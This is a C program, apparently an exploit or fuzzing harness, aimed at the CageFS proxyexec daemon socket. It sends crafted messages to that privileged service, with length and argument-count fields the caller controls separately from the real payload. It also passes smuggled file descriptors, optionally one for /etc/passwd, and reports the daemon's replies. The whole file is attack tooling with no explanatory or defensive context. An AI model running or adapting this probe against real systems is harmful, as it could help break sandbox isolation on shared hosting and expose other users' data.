#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <poll.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <sys/un.h>
#include <sys/stat.h>
#include <fcntl.h>
int main(int argc,char**argv){
 int mode=0,nfd=3; unsigned long plen=0,nargs=0;
 if(argc>1)mode=atoi(argv[1]);
 if(argc>2)plen=strtoul(argv[2],0,0);
 if(argc>3)nargs=strtoul(argv[3],0,0);
 if(argc>4)nfd=atoi(argv[4]);
 unsigned char*buf=malloc(3000000); if(buf==0)return 2;
 size_t blen=0; ssize_t rd;
 while((rd=read(0,buf+blen,3000000-blen))>0)blen=blen+rd;
 if(plen==0)plen=blen;
 int s=socket(AF_UNIX,SOCK_STREAM,0); struct sockaddr_un a; memset(&a,0,sizeof(a)); a.sun_family=AF_UNIX; strncpy(a.sun_path,"/var/lib/proxyexec/cagefs.sock/socket",sizeof(a.sun_path)-1);
 if(connect(s,(struct sockaddr*)&a,sizeof(a))<0)return 3;
 int sv[2]; if(socketpair(AF_UNIX,SOCK_STREAM,0,sv)<0)return 4;
 int fds[4]={sv[1],sv[1],sv[1],-1};
 if(nfd==9)fds[3]=open("/etc/passwd",O_RDONLY);
 unsigned char hdr[8]; unsigned int p=(unsigned int)plen,n=(unsigned int)nargs; memcpy(hdr,&p,4); memcpy(hdr+4,&n,4);
 char ctrl[CMSG_SPACE(sizeof(int)*4)]; memset(ctrl,0,sizeof(ctrl));
 struct msghdr m; struct iovec iov[2];
 iov[0].iov_base=hdr; iov[0].iov_len=8;
 size_t first=blen; if(first>0x2000)first=0x2000;
 iov[1].iov_base=buf; iov[1].iov_len=first;
 int niov=1; if(first>0)niov=2;
 memset(&m,0,sizeof(m)); m.msg_iov=iov; m.msg_iovlen=niov;
 if(nfd>0){ m.msg_control=ctrl; m.msg_controllen=CMSG_SPACE(sizeof(int)*nfd); struct cmsghdr*c=CMSG_FIRSTHDR(&m); c->cmsg_level=SOL_SOCKET; c->cmsg_type=SCM_RIGHTS; c->cmsg_len=CMSG_LEN(sizeof(int)*nfd); memcpy(CMSG_DATA(c),fds,sizeof(int)*nfd); }
 if(sendmsg(s,&m,0)<0)return 5;
 size_t rest=blen-first,sent=0; while(sent<rest){ ssize_t w=send(s,buf+first+sent,rest-sent,0); if(w<=0)break; sent=sent+w; }
 close(sv[1]);
 char b[4096]; int el=0,doo=0,dos=0;
 while(el<5000){ if((doo!=0)&&(dos!=0))break; struct pollfd pp[2]; int nf=0,io=-1,is=-1;
   if(doo==0){pp[nf].fd=sv[0];pp[nf].events=POLLIN;io=nf;nf=nf+1;}
   if(dos==0){pp[nf].fd=s;pp[nf].events=POLLIN;is=nf;nf=nf+1;}
   int r=poll(pp,nf,200); el=el+200; if(r<=0)continue;
   if((io>=0)&&((pp[io].revents&(POLLIN|POLLHUP))!=0)){ ssize_t rr=read(sv[0],b,sizeof(b)); if(rr>0)write(1,b,rr); else if(rr==0)doo=1; else if((errno!=EAGAIN)&&(errno!=EINTR))doo=1; }
   if((is>=0)&&((pp[is].revents&(POLLIN|POLLHUP))!=0)){ unsigned int st=0; ssize_t rr=read(s,&st,4); if(rr==4){ char ob[16]; const char*hx="0123456789abcdef"; int k; ob[0]='[';ob[1]='S';ob[2]='T';ob[3]=']';ob[4]=' '; for(k=0;k<8;k=k+1){ob[5+k]=hx[(st>>(28-4*k))&15];} ob[13]='\n'; write(2,ob,14);} else {write(2,"[SR]\n",5);} dos=1; }
 }
 if(doo==0)write(2,"[TO]\n",5);
 return 0;
}
